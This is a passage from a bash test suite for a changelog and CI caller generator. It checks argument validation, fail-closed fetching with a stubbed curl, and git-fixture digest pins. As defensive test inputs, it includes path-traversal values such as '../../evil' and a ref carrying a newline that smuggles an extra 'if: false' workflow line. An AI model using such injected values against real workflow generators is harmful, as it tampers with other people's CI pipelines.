  && pass "contract-test preserves generator parameters and checks caller-specific directories" \
  || fail "contract-test does not bind the selected release parameters"

# Each case names the check that must refuse it: several share an option, and a
# case whose own check is gone is often still refused by a neighbor.
# `read -a` splits each sequence into arguments without glob expansion.
while IFS='|' read -r bad_args bad_args_reason; do
  read -r -a bad_argv <<<"$bad_args"
  expect_generator_refusal "$bad_args_reason" \
    "release-node rejects invalid or duplicate parameters: $bad_args" \
    "release-node accepted invalid or duplicate parameters: $bad_args" \
    release-node "$sha" "${bad_argv[@]}"
done <<'BAD_ARGS'
--scope Acme|scope must be a lowercase npm scope such as @verjson
--scope @Acme|scope must be a lowercase npm scope such as @verjson
--scope @acme/other|scope must be a lowercase npm scope such as @verjson
--scope @acme --scope @other|--scope was repeated
--node-version lts/*|node version must be a numeric major, major.minor, or major.minor.patch
--node-version 022|node version must be a numeric major, major.minor, or major.minor.patch
--node-version 22.0.0.1|node version must be a numeric major, major.minor, or major.minor.patch
--node-version 24 --node-version 22|--node-version was repeated
--default-prefix schema-v|--default-prefix and --default-component must be provided together
--default-component cli-schema|--default-prefix and --default-component must be provided together
--default-prefix v --default-component cli-schema|--default-prefix must be a lowercase stream name followed by -v
--default-prefix Schema-v --default-component cli-schema|--default-prefix must be a lowercase stream name followed by -v
--default-prefix schema --default-component cli-schema|--default-prefix must be a lowercase stream name followed by -v
--default-prefix schema-v --default-component CLI-schema|--default-component must be a 1-64 character lowercase component identifier
--default-prefix schema-v --default-component -cli-schema|--default-component must be a 1-64 character lowercase component identifier
--default-prefix schema-v --default-component aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa|--default-component must be a 1-64 character lowercase component identifier
--default-prefix schema-v --default-prefix other-v --default-component cli-schema|--default-prefix was repeated
--default-prefix schema-v --default-component cli-schema --default-component other|--default-component was repeated
--package-dir ../compat|package dir may not contain . or .. segments
--package-dir /tmp/compat|package dir must be a normalized repository-relative path
--package-dir -compat|package dir must be a normalized repository-relative path
--package-dir ~compat|package dir must be a normalized repository-relative path
--package-dir compat --package-dir compat|duplicate package dir: compat
--package-dir .|duplicate package dir: .
BAD_ARGS
while IFS='|' read -r bad_assets bad_assets_reason; do
  read -r -a bad_assets_argv <<<"$bad_assets"
  expect_generator_refusal "$bad_assets_reason" \
    "release-node rejects invalid release assets: $bad_assets" \
    "release-node accepted invalid release assets: $bad_assets" \
    release-node "$sha" "${bad_assets_argv[@]}"
done <<'BAD_ASSETS'
--release-asset ../schema.graphql|--release-asset must be a normalized repository-relative path
--release-asset /tmp/schema.graphql|--release-asset must be a normalized repository-relative path
--release-asset contract/./schema.graphql|--release-asset must be a normalized repository-relative path
--release-asset contract/schema.graphql --release-asset contract/schema.graphql|release asset paths must be unique
--release-asset a/schema.graphql --release-asset b/schema.graphql|release asset basenames must be unique
BAD_ASSETS
expect_generator_refusal '--release-asset is accepted only by release-node and contract-test' \
  "non-release-node modes reject release assets" "workflow mode accepted release assets" \
  workflow "$sha" --release-asset contract/schema.graphql
expect_generator_refusal 'release parameters are accepted only by release-node, release-artifact, release-snapshot and contract-test' \
  "non-release generator modes reject release-only parameters" "workflow mode accepted release-only parameters" \
  workflow "$sha" --scope @acme

# 7. The emitted renderer fails closed when the contract cannot be fetched, and
# leaves no partial file behind for the next run to exec as if it were the
# contract. Exercised with a stubbed curl so no network is required.
# Redefined once the adopter scheduler exists. Early exits only remove the scratch tree.
drain_adopter_jobs() { :; }
trap 'drain_adopter_jobs; rm -rf "$tmproot"' EXIT
mkdir -p "$tmproot/repo/scripts" "$tmproot/repo/NEXT" "$tmproot/bin" "$tmproot/cache"
printf '%s\n' '#!/usr/bin/env bash' 'exit 1' > "$tmproot/bin/curl"
chmod +x "$tmproot/bin/curl"
printf '%s\n' "$renderer" > "$tmproot/repo/scripts/render-next.sh"

set +e
PATH="$tmproot/bin:$PATH" XDG_CACHE_HOME="$tmproot/cache" \
  bash "$tmproot/repo/scripts/render-next.sh" >/dev/null 2>"$tmproot/err"
rc=$?
# Back to the file's own mode, not -e: this suite reports every failure and
# summarizes at the end, so leaving -e on would abort at the first one and skip
# the summary — silently, and increasingly so as assertions are appended below.
set +e

[ "$rc" -ne 0 ] \
  && pass "generated renderer exits non-zero when the contract cannot be fetched" \
  || fail "generated renderer exited 0 despite a failed fetch"
grep -q 'cannot fetch the changelog contract' "$tmproot/err" \
  && pass "generated renderer reports why the fetch failed" \
  || fail "generated renderer gave no fetch-failure diagnostic"
[ -z "$(find "$tmproot/cache" -name '.changelog.*' 2>/dev/null)" ] \
  && pass "generated renderer leaves no partial download behind" \
  || fail "generated renderer left a partial download in the cache"
[ ! -f "$tmproot/cache/verjson-changelog/$sha/changelog.py" ] \
  && pass "generated renderer does not create the contract on failure" \
  || fail "generated renderer created a contract file from a failed fetch"

# 8. The generated contract test must survive the thing it protects.
#
# Three repositories hand-copied a contract test asserting a PRE-RELEASE tree:
# named fragment titles, hashed released entries, "no CHANGELOG.md yet",
# "render-released is empty". `release` consumes NEXT/, writes
# CHANGELOG/<version>.md and generates the root CHANGELOG.md, so every one of
# those is false the moment the contract works as intended. Adopters wire the
# suite into `npm test`, which release workflows run before publishing, so the
# first dispatched release pushed its tag and then died in the publish job:
# orphaned tag, nothing published, main red thereafter (#309).
#
# The load-bearing assertion is therefore not "it emits valid bash" but "it
# exits 0 against an adopter BOTH before and after a real release".


# 4b. The generator ships the suite that covers it (#1380). Nothing generated
# the ADR-index test, so ~95 adopters each hand-wrote one, and a hand-written
# copy rots without saying so: one built every fixture in a shape the generator
# rejects and stayed green for months, because every case ahead of the first
# successful run asserted a rejection and duly got one, for the wrong reason.
#
# Assert the emitted suite IS the canonical one, rewritten only where the
# adopter layout requires, rather than a second body maintained here.
expected_adr_index_test="$(
  printf '%s\n' "$(git -C "$repo_root" show "$sha:scripts/ci-gate/gen-adr-index.test.sh")" \
    | tail -n +2 \
    | sed 's|^repo_root="\$(cd "\$here/\.\./\.\." && pwd)"$|repo_root="$(cd "$here/.." \&\& pwd)"|'
)"
printf '%s\n' "$adr_index_test" | grep -F 'repo_root="$(cd "$here/.." && pwd)"' >/dev/null \
  && ! printf '%s\n' "$adr_index_test" | grep -F 'repo_root="$(cd "$here/../.." && pwd)"' >/dev/null \
  && pass "adr-index-test resolves the repository root from the adopter's scripts/ layout" \
  || fail "adr-index-test did not rewrite the repository root for the adopter layout"
cmp -s <(printf '%s\n' "$adr_index_test" | sed '1,/^# CONTRACT_REF=/d') <(printf '%s\n' "$expected_adr_index_test") \
  && pass "adr-index-test emits the canonical suite, not a second hand-kept body" \
  || fail "adr-index-test body diverges from the canonical scripts/ci-gate/gen-adr-index.test.sh"
printf '%s\n' "$adr_index_test" | grep -E "^# CONTRACT_REF=$sha\$" >/dev/null \
  && grep -qF 'Generated by verJSON/.github scripts/gen-changelog-caller.sh' <<<"$adr_index_test" \
  && pass "adr-index-test records the pin and its generated provenance" \
  || fail "adr-index-test does not record the pin it was generated at"
printf '%s\n' "$adr_index_test" | bash -n 2>/dev/null \
  && pass "adr-index-test emits valid bash" || fail "adr-index-test emits invalid bash"

# The suite has to actually exercise the generator from the adopter's layout,
# not merely parse there. Run the two generated files together the way an
# adopter runs them.
adr_suite_adopter="$tmproot/adr-suite-adopter"
mkdir -p "$adr_suite_adopter/scripts" "$adr_suite_adopter/docs/decisions"
printf '%s\n' "$adr_index_generator" >"$adr_suite_adopter/scripts/gen-adr-index.sh"
printf '%s\n' "$adr_index_test" >"$adr_suite_adopter/scripts/gen-adr-index.test.sh"
chmod +x "$adr_suite_adopter/scripts/gen-adr-index.sh"
printf '# Decisions\n\n<!-- BEGIN ADR INDEX -->\n<!-- END ADR INDEX -->\n' \
  >"$adr_suite_adopter/docs/decisions/README.md"
if bash "$adr_suite_adopter/scripts/gen-adr-index.test.sh" >"$tmproot/adr-adopter.log" 2>&1; then
  pass "the generated suite passes against the generated generator in an adopter layout"
else
  fail "the generated suite failed in an adopter layout: $(tail -3 "$tmproot/adr-adopter.log")"
fi
# A suite that cannot fail is the defect #1380 reports, so prove this one still
# detects a broken generator rather than only that it exits 0.
# The suite exits 1 once any case failed, so the two calendar cases the mutant
# breaks are what show it was detected, not a fixture the suite could not run.
sed -i 's/^  \[ "\$day" -le "\$max_day" \]$/  return 0/' "$adr_suite_adopter/scripts/gen-adr-index.sh"
adr_mutant_status=0
bash "$adr_suite_adopter/scripts/gen-adr-index.test.sh" >"$tmproot/adr-adopter-mutant.log" 2>&1 \
  || adr_mutant_status=$?
if [ "$adr_mutant_status" -eq 0 ]; then
  fail "the generated suite passed against a generator that accepts impossible dates"
elif [ "$adr_mutant_status" -eq 1 ] \
  && grep -qxF 'FAIL - impossible calendar date must fail (#78)' "$tmproot/adr-adopter-mutant.log" \
  && grep -qxF 'FAIL - non-leap February 29 must fail (#78)' "$tmproot/adr-adopter-mutant.log"; then
  pass "the generated suite detects a broken generator instead of passing vacuously"
else
  fail "the generated suite failed against the impossible-date generator for another reason (exit $adr_mutant_status): $(grep -m3 '^FAIL' "$tmproot/adr-adopter-mutant.log" | tr '\n' ' ')"
fi

# The suite is a member of the generated set, so the contract test pins its
# digest exactly as it pins the generator's — a partial regeneration fails there.
adr_index_test_digest="$(printf '%s\n' "$adr_index_test" | sha256sum | cut -d' ' -f1)"
grep -qE "^ADR_INDEX_TEST_SHA256=\"$adr_index_test_digest\"\$" "$emitted" \
  && pass "the contract test pins the digest of the emitted ADR-index suite" \
  || fail "the contract test does not pin the emitted ADR-index suite's digest"
grep -qF 'Generate the canonical ADR-index test at $CONTRACT_REF in a clean temporary checkout' "$emitted" \
  && ! grep -qF '> scripts/gen-adr-index.test.sh' "$emitted" \
  && pass "the contract test names how to acquire the pinned ADR-index suite" \
  || fail "ADR-index test guidance is missing or includes a truncating redirection"
# Only an adopter that opted into ADR checking owes the suite. A repository with
# no docs/decisions/ must not be made to carry it.
adr_test_gate="$(sed -n '/^validate_adr_generator()/,/^}/p' "$emitted")"
grep -qF 'scripts/gen-adr-index.test.sh' <<<"$adr_test_gate" \
  && pass "the ADR-index suite requirement is gated on adr-index: true" \
  || fail "the ADR-index suite requirement is not confined to the adr-index gate"

# Both ADR pins must digest what their mode writes, not the resolver's raw
# bytes: the two agree only while the canonical file ends in exactly one
# newline, and the day one did not, every adopter would fail a contract test
# against a file it had just regenerated correctly.
empty_digest="$(printf '' | sha256sum | cut -d' ' -f1)"
# A mode that emits nothing makes this comparison agree with itself: the pin and
# the mode would both digest an empty stream, so the assertion has to establish
# that bytes were written before it can read anything into them matching.
for pinned in "ADR_INDEX_SHA256:adr-index-generator" "ADR_INDEX_TEST_SHA256:adr-index-test"; do
  pin_name="${pinned%%:*}"
  pin_mode="${pinned#*:}"
  pin_recorded="$(grep -m1 "^$pin_name=" "$emitted" | cut -d'"' -f2)"
  pin_bytes="$tmproot/pin-$pin_mode.out"
  pin_mode_status=0
  bash "$gen" "$pin_mode" "$sha" >"$pin_bytes" 2>/dev/null || pin_mode_status=$?
  pin_emitted="$(sha256sum <"$pin_bytes" | cut -d' ' -f1)"
  if [ "$pin_mode_status" != 0 ] || [ ! -s "$pin_bytes" ]; then
    # Bytes on disk are what makes the rest of this comparison mean anything: an
    # empty file digests to the empty-string hash on both sides and agrees with
    # itself, so `-s` is the assertion, not a redundant guard in front of one.
    fail "$pin_mode emitted nothing, so $pin_name would match it only vacuously"
  elif [ -n "$pin_recorded" ] && [ "$pin_recorded" = "$pin_emitted" ]; then
    pass "$pin_name digests the bytes $pin_mode writes to disk"
  else
    fail "$pin_name does not match what $pin_mode emits ($pin_recorded vs $pin_emitted)"
  fi
  rm -f "$pin_bytes"
done
# A resolver that produces nothing must pin nothing. `sha256sum` digests an empty
# stream without complaint, and that empty-string digest is a real-looking pin no
# adopter file can ever match — it would turn a refusal to emit into a contract
# test that simply cannot be satisfied, and make the emitted `[ -n ... ]` guards
# vacuously true. Build a ref whose canonical suite has lost the line the rewrite
# anchors on, and require an empty pin rather than a digest.
# The fixture commit is written into a scratch object store: `hash-object -w`
# and `commit-tree` would otherwise leave dangling objects in the real
# repository for a test that only needs them for the length of this block.
mutated_objects="$tmproot/mutated-objects"
staged_fixture=true
mkdir -p "$mutated_objects" || {
  fail "could not create the scratch object store for the ADR-index refusal fixture"
  staged_fixture=false
}
# Absolute: a relative alternate resolves against each child process's cwd, and
# the generator runs git from its own directory. Assigning through `export` would
# report export's own status rather than rev-parse's, leaving the bare path
# "/objects" behind and degrading this block into a silent skip.
common_git_dir=""
git_dir_status=0
common_git_dir="$(git -C "$repo_root" rev-parse --path-format=absolute --git-common-dir)" || git_dir_status=$?
if [ "$git_dir_status" -ne 0 ] || [ -z "$common_git_dir" ]; then
  fail "could not resolve the object store for the ADR-index refusal fixture"
  staged_fixture=false
else
  # Exported only once the path is known good: the empty-generator block below
  # is not gated on $staged_fixture, so publishing a bare "/objects" here would
  # starve it of every object rather than skip it.
  export GIT_ALTERNATE_OBJECT_DIRECTORIES="$common_git_dir/objects"
  export GIT_OBJECT_DIRECTORY="$mutated_objects"
fi
# A zero-length mktemp file is a deliberately empty index for read-tree to fill;
# were read-tree to fail, the tree below would carry one path and quietly make
# this whole block vacuous, so its status is checked.
mutated_index="$(mktemp)"
if [ "$staged_fixture" = true ]; then
  GIT_INDEX_FILE="$mutated_index" git -C "$repo_root" read-tree "$sha" \
    || { fail "could not stage the pinned tree for the ADR-index refusal fixture"; staged_fixture=false; }
fi
# Every assertion below consumes this fixture. When staging fails they receive an
# empty ref and report their own unrelated failures, which is exactly how a wrong
# alternates path surfaced as "adr-index-test did not refuse as documented"
# instead of as the staging failure it was. Skip them rather than let one cause
# produce three misleading verdicts; the suite still runs its ~1800 sibling lines.
if [ "$staged_fixture" = true ]; then
  mutated_suite="$(mktemp)"
  # An unchecked `show | sed` is the worst of the construction faults: a path
  # that no longer exists leaves an empty file, `hash-object` writes an empty
  # blob, and the generator then refuses it with the very message this block
  # asserts — a green run that tested nothing.
  git -C "$repo_root" show "$sha:scripts/ci-gate/gen-adr-index.test.sh" \
    | sed 's|^repo_root=.*|repo_root="$(git rev-parse --show-toplevel)"|' >"$mutated_suite"
  show_status=${PIPESTATUS[0]}
  mutated_tree=""
  if [ "$show_status" -ne 0 ] || [ ! -s "$mutated_suite" ]; then
    fail "could not read the canonical ADR-index suite for the refusal fixture"
    staged_fixture=false
  elif ! mutated_blob="$(git -C "$repo_root" hash-object -w "$mutated_suite")" \
    || [ -z "$mutated_blob" ]; then
    fail "could not write the mutated ADR-index suite blob"
    staged_fixture=false
  elif ! GIT_INDEX_FILE="$mutated_index" git -C "$repo_root" update-index \
    --cacheinfo 100644,"$mutated_blob",scripts/ci-gate/gen-adr-index.test.sh; then
    # Left unchecked this does not fail — it leaves the original blob in the
    # index, so the fixture is simply not mutated and the assertions below
    # report the branch under test as misbehaving.
    fail "could not replace the ADR-index suite in the refusal fixture"
    staged_fixture=false
  elif ! mutated_tree="$(GIT_INDEX_FILE="$mutated_index" git -C "$repo_root" write-tree)" \
    || [ -z "$mutated_tree" ]; then
    fail "could not write the ADR-index refusal fixture tree"
    staged_fixture=false
  fi
fi

if [ "$staged_fixture" = true ]; then
  # commit-tree refuses without a committer identity, and a CI runner has none
  # configured: it dies with "unable to auto-detect email address". Supply one
  # through the environment rather than writing git config, so the fixture needs
  # nothing of the host and leaves nothing behind.
  mutated_sha="$(
    GIT_AUTHOR_NAME='changelog-caller-contract' \
    GIT_AUTHOR_EMAIL='changelog-caller-contract@invalid' \
    GIT_COMMITTER_NAME='changelog-caller-contract' \
    GIT_COMMITTER_EMAIL='changelog-caller-contract@invalid' \
    git -C "$repo_root" commit-tree "$mutated_tree" -p "$sha" -m 'anchor removed'
  )"
  # Without this the block continues with an empty ref, the generator refuses it
  # on ref validation, and the assertions below report that refusal as though the
  # branch under test had misbehaved. Every verdict past here needs a real ref.
  [ -n "$mutated_sha" ] || {
    fail "could not build the ADR-index refusal fixture commit"
    staged_fixture=false
  }
fi
rm -f "$mutated_index" "${mutated_suite:-}"

if [ "$staged_fixture" = true ]; then
  # The scratch store stays exported until the last assertion below: the fixture
  # commit lives only there, so a child generator that cannot read it fails at
  # digest resolution instead of reaching the refusal branch being asserted.

  refusal_err="$tmproot/adr-index-test-refusal.err"
  refusal_status=0
  bash "$gen" adr-index-test "$mutated_sha" >/dev/null 2>"$refusal_err" \
    || refusal_status=$?
  # Status 3 and the stated reason, not merely nonzero: distinguishing a refusal
  # from a failure to resolve is the whole point of the branch being asserted.
  if [ "$refusal_status" = 3 ] \
    && grep -q 'no longer resolves its repository root as expected' "$refusal_err"; then
    pass "adr-index-test refuses with status 3 once its rewrite anchor is gone"
  else
    fail "adr-index-test did not refuse as documented (status=$refusal_status): $(tail -1 "$refusal_err")"
  fi

  read_generated_fixture mutated_contract contract-test "$mutated_sha"
  mutated_pin="$(grep -m1 '^ADR_INDEX_TEST_SHA256=' <<<"$mutated_contract" | cut -d'"' -f2)"
  # An empty pin is only evidence if a contract test was emitted at all: a mode
  # that failed wholesale also yields an empty pin, and would otherwise report the
  # pass this assertion is supposed to earn.
  if ! grep -q "^CONTRACT_REF=\"$mutated_sha\"$" <<<"$mutated_contract"; then
    fail "contract-test emitted nothing for a ref whose ADR-index suite cannot be rewritten"
  elif [ -z "$mutated_pin" ]; then
    pass "an unresolvable ADR-index suite pins nothing rather than the empty digest"
  elif [ "$mutated_pin" = "$empty_digest" ]; then
    fail "an unresolvable ADR-index suite pinned the empty-string digest, which no adopter file can match"
  else
    fail "an unresolvable ADR-index suite pinned an unexpected digest: $mutated_pin"
  fi
fi
unset GIT_OBJECT_DIRECTORY GIT_ALTERNATE_OBJECT_DIRECTORIES

# The other end of the same fault: a resolver can succeed and yield nothing — an
# empty blob at the ref, or a 200 with an empty body. `printf` would turn that
# into a lone newline, non-empty enough to satisfy every downstream guard while
# pinning a real-looking digest over a one-byte generator.
#
# This fixture deliberately writes into the real object store rather than the
# scratch one above. The assertions below require the generator to *emit* at the
# fixture ref, not merely to refuse it, so the child process has to be able to
# read the fixture back — and a refusal is indistinguishable from an unreadable
# ref, which is how an assertion of this shape goes vacuously green. A handful of
# unreferenced loose objects in a test checkout is the cheaper trade.
newline_digest="$(printf '\n' | sha256sum | cut -d' ' -f1)"
empty_sha=""
empty_tree=""
empty_index="$(mktemp)"
# Every step here is checked: a fixture built by several plumbing commands that
# reports only the first one's status turns a later failure into an apparent
# misbehavior of the branch under test.
if ! GIT_INDEX_FILE="$empty_index" git -C "$repo_root" read-tree "$sha"; then
  fail "could not stage the pinned tree for the empty-generator fixture"
elif ! empty_blob="$(git -C "$repo_root" hash-object -w -t blob /dev/null)" \
  || [ -z "$empty_blob" ]; then
  fail "could not write the empty generator blob"
elif ! GIT_INDEX_FILE="$empty_index" git -C "$repo_root" update-index \
  --cacheinfo 100644,"$empty_blob",scripts/gen-adr-index.sh; then
  fail "could not replace gen-adr-index.sh in the empty-generator fixture"
elif ! empty_tree="$(GIT_INDEX_FILE="$empty_index" git -C "$repo_root" write-tree)" \
  || [ -z "$empty_tree" ]; then
  fail "could not write the empty-generator fixture tree"
else
  empty_sha="$(
    GIT_AUTHOR_NAME='changelog-caller-contract' \
    GIT_AUTHOR_EMAIL='changelog-caller-contract@invalid' \
    GIT_COMMITTER_NAME='changelog-caller-contract' \
    GIT_COMMITTER_EMAIL='changelog-caller-contract@invalid' \
    git -C "$repo_root" commit-tree "$empty_tree" -p "$sha" -m 'generator emptied'
  )"
  [ -n "$empty_sha" ] || fail "could not build the empty-generator fixture commit"
fi
rm -f "$empty_index"

if [ -n "$empty_sha" ]; then
  # Any nonzero status would otherwise read as the refusal under test, and an
  # unresolvable ref exits 1 from a much earlier guard — the very regression the
  # object-store fix above repaired. Anchor on a sibling mode that resolves the
  # same ref through the same plumbing, then require the refusal's own reason.
  anchor_err="$tmproot/empty-generator-anchor.err"
  if ! bash "$gen" adr-index-test "$empty_sha" 2>"$anchor_err" | grep . >/dev/null; then
    # Carry the reason out: this fixture has now failed for three host-specific
    # causes (a linked worktree's git dir, a runner's missing committer identity,
    # a scratch object store the child could not read), and each time the verdict
    # alone said nothing about which.
    fail "the empty-generator fixture is not resolvable, so its refusal proves nothing: $(head -3 "$anchor_err")"
  else
    empty_refusal="$tmproot/empty-generator.err"
    if bash "$gen" adr-index-generator "$empty_sha" >/dev/null 2>"$empty_refusal"; then
      fail "adr-index-generator emitted a lone newline for an empty canonical generator"
    elif grep -q 'the canonical scripts/gen-adr-index.sh is empty at' "$empty_refusal"; then
      pass "adr-index-generator refuses an empty canonical generator rather than emitting a newline"
    else
      fail "adr-index-generator refused the empty canonical generator for another reason: $(cat "$empty_refusal")"
    fi
    rm -f "$empty_refusal"
  fi
  rm -f "$anchor_err"

  read_generated_fixture empty_contract contract-test "$empty_sha"
  empty_pin="$(grep -m1 '^ADR_INDEX_SHA256=' <<<"$empty_contract" | cut -d'"' -f2)"
  if ! grep -q "^CONTRACT_REF=\"$empty_sha\"$" <<<"$empty_contract"; then
    fail "contract-test emitted nothing for a ref whose ADR-index generator is empty"
  elif [ -z "$empty_pin" ]; then
    pass "an empty canonical generator pins nothing rather than the digest of a newline"
  elif [ "$empty_pin" = "$newline_digest" ]; then
    fail "an empty canonical generator pinned the digest of a lone newline"
  else
    fail "an empty canonical generator pinned an unexpected digest: $empty_pin"
  fi
fi

# The pin is taken from the mode's emitted form, not the resolver's raw bytes.
# Those two agree for as long as the canonical generator ends in exactly one
# trailing newline, which it does today — so at $sha the loop above passes
# whichever source the pin came from, and the unification it exists to protect
# is asserted only in prose. Build the day it stops agreeing: a canonical
# generator carrying one extra trailing newline, where the emitted form (which
# normalizes to exactly one) and the raw bytes have different digests. Under a
# resolver-sourced pin the adopter's contract test would fail against a file it
# had just regenerated correctly, and this fixture is what catches that.
#
# Both fixtures below are pinned to a temporary ref for the length of the block.
# They are otherwise unreferenced loose objects in the shared store, and a
# concurrent `git gc --auto` between construction and read-back makes them
# unresolvable — which fails closed, but as noise rather than a verdict.
newline_ref="refs/tmp/changelog-caller-contract/$$-empty-generator"
[ -n "${empty_sha:-}" ] && git -C "$repo_root" update-ref "$newline_ref" "$empty_sha"

padded_ref="refs/tmp/changelog-caller-contract/$$-padded-generator"
padded_sha=""
padded_index="$(mktemp)"
padded_blob_file="$tmproot/padded-generator.sh"
# Every plumbing step is checked separately: a fixture built by a chain that
# reports only the first status turns a later construction failure into an
# apparent misbehavior of the branch under test.
if ! git -C "$repo_root" show "$sha:scripts/gen-adr-index.sh" >"$padded_blob_file"; then
  fail "could not read the canonical generator for the padded-newline fixture"
elif ! printf '\n' >>"$padded_blob_file"; then
  fail "could not pad the canonical generator with a second trailing newline"
elif ! GIT_INDEX_FILE="$padded_index" git -C "$repo_root" read-tree "$sha"; then
  fail "could not stage the pinned tree for the padded-newline fixture"
elif ! padded_blob="$(git -C "$repo_root" hash-object -w -t blob "$padded_blob_file")" \
  || [ -z "$padded_blob" ]; then
  fail "could not write the padded generator blob"
elif ! GIT_INDEX_FILE="$padded_index" git -C "$repo_root" update-index \
  --cacheinfo 100644,"$padded_blob",scripts/gen-adr-index.sh; then
  fail "could not replace gen-adr-index.sh in the padded-newline fixture"
elif ! padded_tree="$(GIT_INDEX_FILE="$padded_index" git -C "$repo_root" write-tree)" \
  || [ -z "$padded_tree" ]; then
  fail "could not write the padded-newline fixture tree"
else
  padded_sha="$(
    GIT_AUTHOR_NAME='changelog-caller-contract' \
    GIT_AUTHOR_EMAIL='changelog-caller-contract@invalid' \
    GIT_COMMITTER_NAME='changelog-caller-contract' \
    GIT_COMMITTER_EMAIL='changelog-caller-contract@invalid' \
    git -C "$repo_root" commit-tree "$padded_tree" -p "$sha" -m 'generator padded with a second trailing newline'
  )"
  [ -n "$padded_sha" ] || fail "could not build the padded-newline fixture commit"
fi
rm -f "$padded_index"
[ -n "$padded_sha" ] && git -C "$repo_root" update-ref "$padded_ref" "$padded_sha"

if [ -n "$padded_sha" ]; then
  padded_raw_digest="$(sha256sum <"$padded_blob_file" | cut -d' ' -f1)"
  padded_mode="$tmproot/padded-generator.out"
  padded_mode_status=0
  bash "$gen" adr-index-generator "$padded_sha" >"$padded_mode" 2>/dev/null \
    || padded_mode_status=$?
  padded_emitted_digest="$(sha256sum <"$padded_mode" | cut -d' ' -f1)"
  read_generated_fixture padded_contract contract-test "$padded_sha"
  padded_pin="$(grep -m1 '^ADR_INDEX_SHA256=' <<<"$padded_contract" | cut -d'"' -f2)"

  # The fixture only proves anything if the two candidate sources actually
  # disagree at this ref. If padding failed to change the emitted form, the pin
  # would match both and the assertion below would pass vacuously.
  if [ "$padded_mode_status" != 0 ] || [ ! -s "$padded_mode" ]; then
    fail "adr-index-generator emitted nothing at the padded-newline fixture (status=$padded_mode_status)"
  elif [ "$padded_raw_digest" = "$padded_emitted_digest" ]; then
    fail "the padded-newline fixture does not separate the resolver's bytes from the emitted form"
  elif ! grep -q "^CONTRACT_REF=\"$padded_sha\"$" <<<"$padded_contract"; then
    fail "contract-test emitted nothing for the padded-newline fixture"
  elif [ "$padded_pin" = "$padded_raw_digest" ]; then
    fail "ADR_INDEX_SHA256 digests the resolver's raw bytes, which no adopter regenerating the file can match"
  elif [ "$padded_pin" = "$padded_emitted_digest" ]; then
    pass "ADR_INDEX_SHA256 digests the emitted form even when the canonical bytes do not end in one newline"
  else
    fail "ADR_INDEX_SHA256 matched neither source at the padded-newline fixture: $padded_pin"
  fi
  rm -f "$padded_mode"
fi
rm -f "$padded_blob_file"
git -C "$repo_root" update-ref -d "$padded_ref" 2>/dev/null || true
git -C "$repo_root" update-ref -d "$newline_ref" 2>/dev/null || true


contract_validation="$(sed -n '/^  contract-test)/,/^    ;;/p' "$gen")"
if grep -q 'bash -n <"$syntax_input"' <<<"$contract_validation" \
   && ! grep -qE "printf .*\\|[[:space:]]*bash -n" <<<"$contract_validation"; then
  pass "contract-test syntax validation reads a completed file instead of a pipe"
else
  fail "contract-test syntax validation can still race a producer SIGPIPE"
fi

# Captured workflow blocks can be much larger than a pipe buffer. A validator
# such as grep -q or an awk program that exits after its first match may close
# stdin while printf is still writing, making pipefail replace the policy error
# with a producer-side Broken pipe. Feed every captured value by redirection so
# validation status never depends on consumer read-ahead.
emitted_validation="$(sed -n '/^emit_contract_test()/,/^}$/p' "$gen")"
if grep -qE 'printf .*\$\{?(snapshot_job|verify_job|publish_job|first_verify_step|job)' \
    <<<"$emitted_validation"; then
  fail "emitted contract validation still pipes a captured value into an early-exit consumer"
else
  pass "emitted contract validation redirects every captured value without a SIGPIPE producer"
fi

bash -n "$emitted" 2>/dev/null \
  && pass "emitted contract test is valid bash" \
  || fail "emitted contract test does not parse"

for bad in 'main' "$(printf 'main\n  if: false')" '../../evil' "${sha^^}" "${sha}0" ''; do
  expect_generator_refusal 'ref must be a 40-character lowercase commit SHA' \
    "contract-test mode rejects a non-commit ref: '${bad//$'\n'/\\n}'" \
    "contract-test mode accepted a non-commit ref: '$bad'" \
    contract-test "$bad"
done

grep -q "CONTRACT_REF=\"$sha\"" "$emitted" \
  && pass "emitted contract test pins the requested commit" \
  || fail "emitted contract test does not carry the requested pin"

# Each grep below is one of the four shapes that made a hand-copied test a
# release time bomb. None may reappear via the generator.
# Implementation digests are exempt, and only they: CONTRACT_SHA256,
# ADR_INDEX_SHA256 and ADR_INDEX_TEST_SHA256 pin code that is executed, and
# EXPECTED_CODEOWNERS_SHA256 pins a generated member of the adopter set
# (ADR 0210), and the release-mode maps pin the release-state and
# pre-credential verification scripts.
# None of those code hashes changes with a release. The shape this guards
# against is an assertion pinned to repository CONTENT — a released entry's
# hash — which every release
# invalidates (#304, #309).
grep -vE '^(CONTRACT_SHA256|ADR_INDEX_SHA256|ADR_INDEX_TEST_SHA256|EXPECTED_CODEOWNERS_SHA256)="[0-9a-f]{64}"$' "$emitted" \
  | grep -vE '^[[:space:]]+"release-(node|artifact|snapshot|snapshot-resume)": "[0-9a-f]{64}",$' \
  | grep -E '[0-9a-f]{64}' >/dev/null \
  && fail "emitted test hardcodes a content hash of a released entry" \
  || pass "no hashed released entries (a release adds sections)"
grep -qF '[ ! -e "$root/CHANGELOG.md" ]' "$emitted" \
  && fail "emitted test asserts CHANGELOG.md is absent (a release generates it)" \
  || pass "no assertion that the aggregate changelog is absent"
grep -qF 'render-released --repo-root "$root")" ]' "$emitted" \
  && fail "emitted test asserts released history is empty (a release writes it)" \
  || pass "no assertion that released history is empty"
# A bare `^## ` grep is fine — it matches any heading. What must never reappear
# is a heading grep that *names* something, because the only thing an adopter's
# test could name is a fragment title, and a release deletes it. The generator's
# own Newer/Older fixtures are titles it creates itself, so they are exempt.
stray_titles="$(grep -oE "\^## [A-Za-z][^']*" "$emitted" | grep -vxE '\^## (Newer|Older)\$')"
[ -z "$stray_titles" ] \
  && pass "fragment assertions are derived from the tree, not named inline" \
  || fail "emitted test greps for literal fragment titles: $(tr '\n' ' ' <<<"$stray_titles")"

# Bash expands a here-document's command substitutions and ignores their
# status, so a generator function that failed inside one rendered a truncated
# caller and the generator still exited 0. The generator now computes every
# such value before its here-document and returns on failure; these assertions
# keep it that way and prove a failure is fatal.
heredoc_guard="$tmproot/heredoc-substitutions.py"
cat >"$heredoc_guard" <<'PY'
"""Print each command substitution inside an unquoted here-document."""
import re
import sys

# `<<` but not a `<<<` here-string; every opener on a line queues a body.
OPENER = re.compile(r"(?<!<)<<(?!<)(-?)[ \t]*(['\"]?)([A-Za-z_][A-Za-z0-9_]*)\2")


def live_substitutions(line):
    """`$(` or a backtick preceded by an even number of backslashes."""
    for match in re.finditer(r"\$\(|`", line):
